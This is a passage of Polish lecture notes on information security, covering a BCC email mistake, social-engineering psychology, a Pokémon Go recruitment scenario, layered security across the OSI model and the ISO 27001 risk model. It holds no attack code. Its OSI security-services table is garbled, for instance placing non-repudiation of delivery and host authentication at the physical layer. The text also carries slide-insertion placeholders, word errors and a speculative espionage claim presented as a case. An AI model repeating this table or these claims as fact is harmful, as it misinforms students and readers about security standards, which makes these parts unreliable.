2. Pracownik był przeszkolony, ale nie zwrócił uwagi na instrukcje
3. Pracownik miał doświadczenie, ale w poprzednim miejscu pracy używanie pola "TO" było standardową praktyką

Ważne jest, aby systemy informatyczne były projektowane z myślą o bezpieczeństwie, a nie tylko o funkcjonalności. Serwer pocztowy powinien automatycznie blokować możliwość wysyłania wiadomości do dużej liczby odbiorców bez użycia pola BCC, lub przynajmniej wyświetlać ostrzeżenie w takich sytuacjach.

### Ataki socjotechniczne

Ataki socjotechniczne często wykorzystują podatności ludzkiej psychiki, a nie technologiczne luki w systemach. Przykładem może być film przedstawiony na wykładzie, w którym przypadkowi przechodnie byli skłaniani do podania swojego numeru PESEL, nazwiska panieńskiego matki czy kodu PIN karty bankomatowej. W warunkach kontrolowanego eksperymentu, wiele osób ujawniło te poufne informacje pod wpływem presji czasu i poczucia rywalizacji.

Warto zrozumieć mechanizmy psychologiczne wykorzystywane w takich atakach:
- Efekt presji czasu – ograniczenie czasu na decyzję utrudnia racjonalne myślenie
- Efekt rywalizacji – konkurencja z innymi osobami motywuje do działania bez pełnej refleksji
- Autorytet – oficjalnie wyglądające dokumenty lub osoby w mundurach wywołują zaufanie
- Sympatia – przyjazne nastawienie sprawia, że łatwiej ulegamy prośbom

Systemy szkoleniowe w zakresie bezpieczeństwa powinny uwzględniać te aspekty psychologiczne, ucząc pracowników rozpoznawania potencjalnych zagrożeń i reagowania na nie w sposób świadomy i spokojny.

### Przykład z Pokémonami

Ciekawym przykładem wykorzystania czynnika ludzkiego jest opisany na wykładzie przypadek gry Pokémon Go. Specjalne służby mogły wykorzystać popularność tej gry do zwerbowania nieświadomych współpracowników. Osoby gryzące w grę były zachęcane do zdobywania punktów za fotografowanie Pokémonów w określonych lokalizacjach. W rzeczywistości, fotografie te mogły zawierać obiekty o znaczeniu strategicznym lub poufnym.

Mechanizm ten opiera się na kilku zasadach psychologicznych:
- Reguła wzajemności – otrzymujemy wirtualne nagrody za nasze działania
- Reguła konsekwencji – angażujemy się w proces gry i dążymy do osiągnięcia celu
- Reguła dowodu społecznego – wielu innych ludzi bierze udział w grze, więc jest to bezpieczne
- Niska próg wejścia – gra jest darmowa i łatwa w obsłudze

Tego typu ataki są szczególnie niebezpieczne, ponieważ ofiary nie zdają sobie sprawy z faktu współpracy z niepowołanymi osobami. Wymagają one złożonej strategii bezpieczeństwa, która uwzględnia nie tylko ochronę technologiczną, ale także edukację i świadomość społeczną.

## Warstwowe podejście do bezpieczeństwa

Bezpieczeństwo systemów informatycznych powinno być rozumiane w sposób warstwowy. Model ISO/OSI definiuje siedem warstw komunikacji sieciowej, a każda z nich może zawierać mechanizmy bezpieczeństwa:

Rysunek 17: [Slajd przedstawiający warstwowy model usług bezpieczeństwa]
W tym miejscu należy wstawić slajd prezentujący tabelę usług bezpieczeństwa w poszczególnych warstwach modelu OSI:

| Usługa | Warstwa 1 (fizyczna) | Warstwa 2 (łącza danych) | Warstwa 3 (sieciowa) | Warstwa 4 (transportowa) | Warstwa 5 (sesji) | Warstwa 6 (prezentacji) | Warstwa 7 (aplikacji) |
|--------|---------------------|------------------------|---------------------|------------------------|------------------|----------------------|---------------------|
| Uwierzytelnianie tożsamości hosta | ✓ | | | | | | |
| Uwierzytelnianie pochodzenia danych | | ✓ | | | | | |
| Usługi kontroli dostępu | ✓ | ✓ | | | | | |
| Poufność trybu połączeniowego | | | | ✓ | ✓ | ✓ | ✓ |
| Poufność trybu bezpołączeniowego | | | | | ✓ | | ✓ |
| Poufność określonego obszaru systemu | | | ✓ | | ✓ | | |
| Poufność przepływu danych | | | | ✓ | ✓ | | |
| Integralność trybu połączeniowego z odzyskiwaniem | | ✓ | | | ✓ | ✓ | |
| Integralność trybu połączeniowego bez odzyskiwania | | | | | ✓ | ✓ | |
| Integralność trybu bezpołączeniowego | | | | | | ✓ | |
| Integralność trybu połączeniowego określonego obszaru systemu | | | | | ✓ | ✓ | |
| Integralność trybu bezpołączeniowego określonego obszaru systemu | | | | | | ✓ | |
| Niezaprzeczalność pochodzenia | | | | | | ✓ | ✓ |
| Niezaprzeczalność doręczenia | ✓ | | | | | | |

Większość współczesnych rozwiązań bezpieczeństwa jest implementowana na warstwie aplikacji (7), co jest stosunkowo łatwe w realizacji, ale niesie ze sobą ryzyko pojedynczego punktu awarii. Jeżeli mechanizm bezpieczeństwa zostanie zniesiony na tej warstwie, cały system staje się niewykorzystany. Dlatego zalecane jest stosowanie warstwowego podejścia do bezpieczeństwa, gdzie różne mechanizmy ochrony są rozmieszczone na różnych poziomach architektury systemu.

Na przykład, dane wrażliwe mogą być szyfrowane na poziomie aplikacji (warstwa 7), ale dodatkowo cała komunikacja może być zabezpieczona protokołem TLS/SSL (warstwa 6). Sieć może być chroniona przez zapory ogniowe (warstwa 3), a fizyczny dostęp do serwerów może być kontrolowany przez systemy biometyczne (warstwa 1). Takie podejście tworzy wielowarstwową barierę dla potencjalnych ataków.

## Zarządzanie ryzykiem a bezpieczeństwo informacji

Podstawą skutecznego zarządzania bezpieczeństwem jest rozumienie wartości informacji oraz potencjalnych zagrożeń. Norma PN-ISO/IEC 27001 definiuje ramy zarządzania bezpieczeństwem informacji, w których kluczową rolę odgrywa identyfikacja aktywów (informacji) oraz ocena ich wartości.

Rysunek 18: [Slajd przedstawiający model ryzyka w normie PN-ISO/IEC 27001]
W tym miejscu należy wstawić slajd prezentujący model ryzyka z normy PN-ISO/IEC 27001. Diagram pokazuje relacje między następującymi elementami:
- Źródło – jest przyczyną
- Zagrożenie – zagraża
- Podatność – zwiększa
- Działanie – redukuje
- Ryzyko – posiada
- Wymagania – określa
- Wartość – określa
- Informacja – posiada
- Bezpieczeństwo – zabezpiecza
- Zabezpieczenia – redukują

Model ten podkreśla, że bezpieczeństwo nie jest celem samym w sobie, ale środkiem do ochrony wartościowej informacji. Wartość informacji może być różna dla różnych podmiotów – dla firmy może mieć pewną wartość biznesową, ale dla konkurenta lub przestępców jej wartość na czarnym rynku może być znacznie wyższa.

Podczas oceny ryzyka należy uwzględnić:
1. Wartość aktywa (informacji)
2. Potencjalne zagrożenia (atoki, awarie, błędy ludzkie)
3. Istniejące podatności (luki w systemach, brak procedur)
4. Skuteczność obecnych zabezpieczeń
5. Koszt wdrożenia dodatkowych zabezpieczeń

Decyzja o poziomie zabezpieczeń powinna wynikać z analizy kosztów i korzyści. Jeżeli koszt ochrony informacji jest wyższy niż potencjalna strata wynikająca z jej utraty, może być racjonalne zaakceptować pewne ryzyko. Jednak w przypadku ataków celowych (np. na instytucje rządowe czy krytyczną infrastrukturę), kwestia wartości może być drugorzędna wobec konieczności ochrony bezpieczeństwa narodowego.

## Podsumowanie i wnioski

W dobie cyfrowej bezpieczeństwo nie jest tylko kwestią technologiczną, ale złożonym problemem interdyscyplinarnym, obejmującym aspekty:
- Technologiczne – zabezpieczenie systemów i danych
- Proceduralne – definiowanie procesów i procedur bezpieczeństwa
- Ludzkie – edukacja użytkowników i ochrona przed manipulacją
- Prawne – zgodność z przepisami i ochrona praw jednostki

Kluczowe wnioski płynące z prezentowanych przypadków i analiz to:

1. Dane są najważniejszym zasobem współczesnej gospodarki. Ich wartość jest tak duża, że instytucje publiczne i prywatne inwestują znaczne środki w ich pozyskiwanie i analizę. Jako użytkownicy powinniśmy być świadomymi właścicielami naszych danych i krytycznie oceniać sytuacje, w których możemy je ujawniać.

2. Bezpieczeństwo musi być rozumiane w sposób kompleksowy. Ochrona tylko jednej warstwy systemu (np. samej aplikacji) jest niewystarczająca. Niezbędne jest warstwowe podejście do bezpieczeństwa, z różnymi mechanizmami ochrony na różnych poziomach architektury.

3. Czynnik ludzki jest zarówno największym atutem, jak i największym słabym punktem systemów bezpieczeństwa. Inwestycja w edukację i świadomość bezpieczeństwa pracowników oraz użytkowników jest równie ważna jak inwestycja w technologiczne mechanizmy ochrony.

4. Inżynieria społeczna to rozwijająca się dziedzina, która wykorzystuje podstawowe mechanizmy ludzkiej psychiki do manipulacji. Zrozumienie zasad psychologicznych stojących za socjotechniką (wzajemność, autorytet, dowód społeczny) pozwala na lepszą ochronę przed tego typu atakami.

5. Regulacje prawne i normy (takie jak PN-ISO/IEC 27001) dostarczają ram do budowania systemów bezpieczeństwa, ale nie zastąpią myślenia krytycznego i adaptacji do zmieniających się zagrożeń. Każdy system bezpieczeństwa powinien być regularnie testowany i aktualizowany.

6. Wartość informacji jest kluczowym elementem w ocenie ryzyka. Decyzje dotyczące poziomu zabezpieczeń powinny wynikać z analizy kosztów i korzyści, a nie tylko z obawy przed każdą możliwą podatnością.

Jako przyszli specjaliści technologiczni, musicie pamiętać o stale ewoluującej naturze zagrożeń i rozwiązań bezpieczeństwa. To, co dziś jest bezpieczne, jutro może okazać się podatne. Ważne jest nie tylko posiadanie wiedzy technicznej, ale także umiejętności krytycznej analizy sytuacji oraz świadomości kontekstu społecznego i etycznego technologii, którymi się zajmujemy.

W erze, w której nasze smartfony zawierają naszą pełną tożsamość cyfrową, utrata urządzenia może oznaczać utratę kontroli nad naszym życiem cyfrowym. Dlatego kluczowe jest korzystanie z mechanizmów uwierzytelniania dwuskładnikowego, szyfrowania danych oraz regularnego tworzenia kopii zapasowych. Pamiętajmy, że bezpieczeństwo to nieustanny proces, a nie stan końcowy. Wymaga on nieustannej uwagi, edukacji i adaptacji do nowych wyzwań.

Warto zwrócić uwagę na ewoluujące standardy bezpieczeństwa, takie jak Krajowy System e-Faktur (KSeF), które zmieniają sposób działania instytucji publicznych i przedsiębiorstw. Systemy te, choć mające na celu uszczelnienie nadzoru, jednocześnie gromadzą ogromne ilości danych, które mogą stanowić atrakcyjny cel dla atakujących. Dlatego ich bezpieczeństwo musi być projektowane od samego początku, a nie dopisywane później jako dodatek.

Podsumowując, świat bezpieczeństwa cyberprzestrzeni to fascynująca dziedzina, która wymaga nieustannego uczenia się i adaptacji. Jako specjaliści, którzy będą projektować i utrzymywać systemy przyszłości, musicie łączyć wiedzę techniczną z zrozumieniem czynnika ludzkiego, kontekstu społecznego i etycznymi implikacjami waszych działań. Tylko takie kompleksowe podejście pozwoli na budowanie naprawdę bezpiecznych i zaufanych systemów dla społeczeństwa.